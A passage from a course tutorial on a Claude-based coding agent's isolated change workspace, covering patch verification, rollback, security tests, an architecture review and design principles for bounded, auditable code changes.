251);stroke:url(#chatgpt-mermaid-\_r_2kt\_-gradient);stroke-width:1;}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].statediagram-cluster rect.outer{rx:5px;ry:5px;filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kt\_ .node .neo-node{stroke:rgb(83, 154, 248);}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].node rect,#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].cluster rect,#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].node polygon{stroke:url(#chatgpt-mermaid-\_r_2kt\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].swimlane.cluster rect{filter:none;}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].node path{stroke:url(#chatgpt-mermaid-\_r_2kt\_-gradient);stroke-width:1px;}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].node .outer-path{filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].node .neo-line path{stroke:rgb(83, 154, 248);filter:none;}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].node circle{stroke:url(#chatgpt-mermaid-\_r_2kt\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].node circle .state-start{fill:#000000;}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].icon-shape .icon{fill:url(#chatgpt-mermaid-\_r_2kt\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].icon-shape .icon-neo path{stroke:url(#chatgpt-mermaid-\_r_2kt\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kt\_ :root{--mermaid-font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;}PREPAREDPATCHEDUNVERIFIEDTESTINGVERIFIED;patchunchangedFAILEDROLLED_BACKREVIEW_READYApply authorized changeRun approved suiteTests passTest failure or timeoutPatch changesRollbackProduce verified artifact

The `VERIFIED` state here is scoped to the configured tests, not a claim that the whole software change is universally correct.

## 8.3 Why independent acceptance still matters

Even if all selected tests pass, a security-sensitive patch may require:

- Negative authorization tests.
- Static analysis.
- Review of the resulting diff.
- Validation against architectural requirements.
- Source and dependency provenance.
- Human approval before merge or deployment.

The final acceptance criteria should be established by trusted application policy.

A model-generated statement that tests passed is not a substitute for the runner's recorded result.

# Part 9 — Rollback, cancellation, and cleanup

There are three different operations to understand.

Rollback restores changed workspace files to the snapshot baseline.

Cleanup deletes the temporary workspace.

Cancellation stops the agent from initiating additional work; it does not automatically reverse everything an external process may have done.

## 9.1 Local rollback

```text
workspace.rollback()assert not workspace.changed

```

The rollback mechanism restores the contents from the trusted original snapshot.

The offline demonstration verifies that the workspace returns to its initial content.

## 9.2 Safe cleanup

Use the application as a context manager:

```sql
with ChangeAgentApplication(    principal=principal,    identity=identity,    grant=grant,    model=model,) as app:    # Perform authorized changes.    ...    manifest = app.patch_artifact()    verification = app.verification_status()# Temporary workspace cleaned up.

```

A production application should persist any artifact that must survive cleanup before disposing of the workspace.

## 9.3 Local rollback is not external compensation

Suppose a test or integration tool sends a message to an external system.

Restoring workspace files does not undo that message.

That is one reason the local runner is limited to trusted fixtures and external network access must be restricted by a real sandbox.

When protected integrations arrive in Module 5, we'll use operation journals and authoritative reconciliation rather than assuming rollback can reverse external side effects.

# Part 10 — Testing and adversarial verification

The complete project passed 64 automated tests.

The suite includes all inherited Module 2 and Module 3 tests, plus the Module 4 change-workflow tests.

## 10.1 Module 4 test coverage

| Test category             | Examples                                           | Outcome |
| ------------------------- | -------------------------------------------------- | ------- |
| Original protection       | Workspace changes leave source snapshot untouched  | Pass    |
| Grant enforcement         | Wrong principal, tenant, path, or run rejected     | Pass    |
| Optimistic concurrency    | Stale SHA-256 denied                               | Pass    |
| Path safety               | Path traversal and ungranted files denied          | Pass    |
| Symlink safety            | Symlink substitution rejected                      | Pass    |
| Hardlink safety           | Hardlinked workspace file rejected                 | Pass    |
| File limits               | Excessive content or changed-file count rejected   | Pass    |
| Rollback                  | Original workspace content restored                | Pass    |
| Cleanup                   | Workspace removed after use                        | Pass    |
| Test admission            | Unapproved suite denied                            | Pass    |
| Execution default         | Tests disabled unless a runner is configured       | Pass    |
| Trusted fixture tests     | Correct exit status and bounded output             | Pass    |
| Timeout                   | Long-running test terminated                       | Pass    |
| Verification freshness    | Later patch changes invalidate prior test receipts | Pass    |
| Agent integration         | Fake model applies patch and requests diff         | Pass    |
| Unauthorized model action | Attempted ungranted edit cannot execute            | Pass    |

## 10.2 Offline demonstration

The executed change demonstration produced:

```text

Run: completed
Original unchanged: True
Workspace changed: True

Patch manifest:
  repository_id: payment
  source_revision: abc123
  changed_files: 1
  before_sha256: 32bfca...
  after_sha256: 338887...
  unified_diff: generated

Rollback restored: True


```

This demonstrates the actual patch lifecycle using a scripted fake model.

The test does not claim that Claude independently found a vulnerability or that the example patch is sufficient for production security.

## 10.3 Remaining adversarial tests

Before running hostile code in a production environment, the following additional checks would be necessary: container escape attempts, namespace and mount isolation, network exfiltration, resource exhaustion, malicious package installation, concurrent filesystem mutation, dependency poisoning, and safe preservation of sandbox artifacts after a crash.

Those require a real isolated execution environment and cannot be established by the current local test suite alone.

# Part 11 — Run Module 4 locally

After extracting the project ZIP, open its directory.

## Install

```bash

cd eia-week8-module4

python -m venv .venv
source .venv/bin/activate

pip install -e '.[test]'


```

## Run all tests

```bash

pytest -q


```

Verified result:

```text

64 passed


```

## Run the read-only repository demonstration

```bash

PYTHONPATH=src python examples/repository_demo.py


```

## Run the new isolated-change demonstration

```bash

PYTHONPATH=src python examples/change_demo.py


```

The new demo requires no Anthropic API key and executes no arbitrary repository test subprocesses.

It exercises the real change-workspace implementation and mandatory policy gate through the fake-model kernel.

# Part 12 — Architecture review

We can now evaluate the Module 4 deliverables.

| Requirement                     | Status                         | Important qualification                         |
| ------------------------------- | ------------------------------ | ----------------------------------------------- |
| Preserve Modules 2–3            | Implemented                    | Existing tests retained                         |
| Isolated writable workspace     | Implemented                    | Private workspace, not OS sandbox               |
| Trusted change grant            | Implemented                    | Must originate from trusted application         |
| Strict write policy             | Implemented                    | Tenant, run, scope, path checks                 |
| Full-file replacement           | Implemented                    | Current SHA-256 required                        |
| Unified diffs                   | Implemented                    | Compared with original snapshot                 |
| Patch provenance                | Implemented                    | Before/after hashes and manifest digest         |
| Workspace rollback              | Implemented                    | Local files only                                |
| Workspace cleanup               | Implemented                    | Normal controlled cleanup                       |
| Named test suites               | Implemented                    | Trusted configuration                           |
| Subprocess resource controls    | Implemented for local fixtures | Not sufficient for hostile code                 |
| Default-denied test execution   | Implemented                    | External sandbox adapter required               |
| Test receipt tracking           | Implemented                    | Bound to current patch digest                   |
| Adversarial tests               | Implemented                    | Defined prototype threat model                  |
| Hardened OS sandbox             | Not implemented                | Required for arbitrary untrusted code           |
| Durable patch persistence       | Not implemented                | Module 5                                        |
| Human approval for merge/deploy | Not implemented                | Module 5                                        |
| Live Claude patch test          | Not executed                   | Requires credentials and controlled environment |

## 12.1 Design verdict

Module 4 is complete as an offline-tested reference for authorized, isolated file changes and patch verification.

It is not yet a production-safe autonomous coding agent for arbitrary repositories.

The key remaining boundary is untrusted code execution. A future sandbox adapter must establish OS isolation independently of Claude's instructions and tool schemas.

## 12.2 What I would preserve as non-negotiable

For every later implementation:

\\[ \text{File Changed} \Rightarrow \text{Authorized Path} \land \text{Valid Change Grant} \land \text{Matching Expected Digest} \\]

\\[ \text{Tests Verified} \Rightarrow \text{Trusted Test Result} \land \text{Exact Patch Identity} \\]

\\[ \text{Patch Prepared} \not\Rightarrow \text{Patch Approved for Deployment} \\]

These distinctions keep engineering autonomy bounded and auditable.

# Part 13 — Connecting Weeks 1–8

| Week                         | Concept applied in Module 4                                 |
| ---------------------------- | ----------------------------------------------------------- |
| Week 1 — Claude API          | Structured tool requests and continuation                   |
| Week 2 — Execution lifecycle | Bounded change workflow and termination                     |
| Week 3 — Tool security       | Typed schemas and trusted dispatch                          |
| Week 4 — Agent SDK           | Separate managed conveniences from actual authorization     |
| Week 5 — Context             | Preserve source evidence and patch provenance               |
| Week 6 — Security            | Least privilege and mandatory enforcement                   |
| Week 6 — Reliability         | Stale-operation rejection and rollback distinctions         |
| Week 6 — Human control       | Separate implementation authority from deployment authority |
| Week 7 — Architecture        | Isolated execution components and explicit contracts        |
| Week 7 — Evaluation          | Independent test receipts and adversarial verification      |
| Week 8, Module 2             | Reused execution kernel                                     |
| Week 8, Module 3             | Reused secure repository reader                             |
| Week 8, Module 4             | Authorized code mutation and verifiable patch artifacts     |

# Module 4 — Knowledge consolidation

## Twelve principles to retain

1. Separate reading from writing. They require different authority and operational controls.
2. Bind changes to trusted grants. The model cannot choose its own repository scope.
3. Keep the original snapshot immutable. All changes should be prepared in a separate workspace.
4. Use optimistic concurrency. Reject edits based on stale file contents.
5. Bound file mutations. Limit paths, count, size, encoding and supported operations.
6. Generate diffs from actual files. Don't trust the model's description of what changed.
7. Preserve patch provenance. Record the source revision and before/after digests.
8. Don't expose arbitrary shell commands. Use named, trusted test configurations.
9. Distinguish subprocess limits from security isolation. Untrusted code requires a hardened sandbox.
10. Bind tests to the exact patch. A later modification invalidates earlier verification evidence.
11. Treat rollback as local compensation. It does not reverse external effects.
12. Keep patch acceptance independent. Passing selected tests isn't authorization to merge or deploy.

## Official references

- [Claude — Tool-use execution contracts](https://platform.claude.com/docs/en/agents-and-tools/tool-use/how-tool-use-works?utm_source=chatgpt.com)
- [Claude — Tool-result handling](https://platform.claude.com/docs/en/agents-and-tools/tool-use/handle-tool-calls?utm_source=chatgpt.com)
- [Claude Agent SDK — Secure deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment?utm_source=chatgpt.com)
- [Claude Agent SDK — Permission architecture](https://code.claude.com/docs/en/agent-sdk/permissions?utm_source=chatgpt.com)
